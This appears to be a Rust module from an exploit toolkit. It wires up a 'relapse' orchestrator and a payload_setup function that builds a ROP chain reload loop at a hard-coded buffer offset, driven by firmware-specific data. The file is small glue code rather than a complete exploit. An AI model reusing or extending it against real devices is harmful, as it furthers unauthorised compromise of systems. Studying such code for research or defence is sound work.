pub mod offsets;
pub mod orchestrator;
pub mod stages;

pub use orchestrator::RelapseOrchestrator;

use crate::firmware::Firmware;
use crate::rop::builder::RopBuilder;

const RELOAD_SIZE: u64 = 0x7000;

/// Payload-specific setup: enter the relapse reload loop.
pub fn payload_setup(r: &mut RopBuilder, _n: u64, buf_off: u64, _fw: &Firmware) {
    let chain_b = r.n_addr(buf_off + 0x41E90);
    r.reload_loop(chain_b, RELOAD_SIZE, Some(r.conn_fd_loc()), None);
}
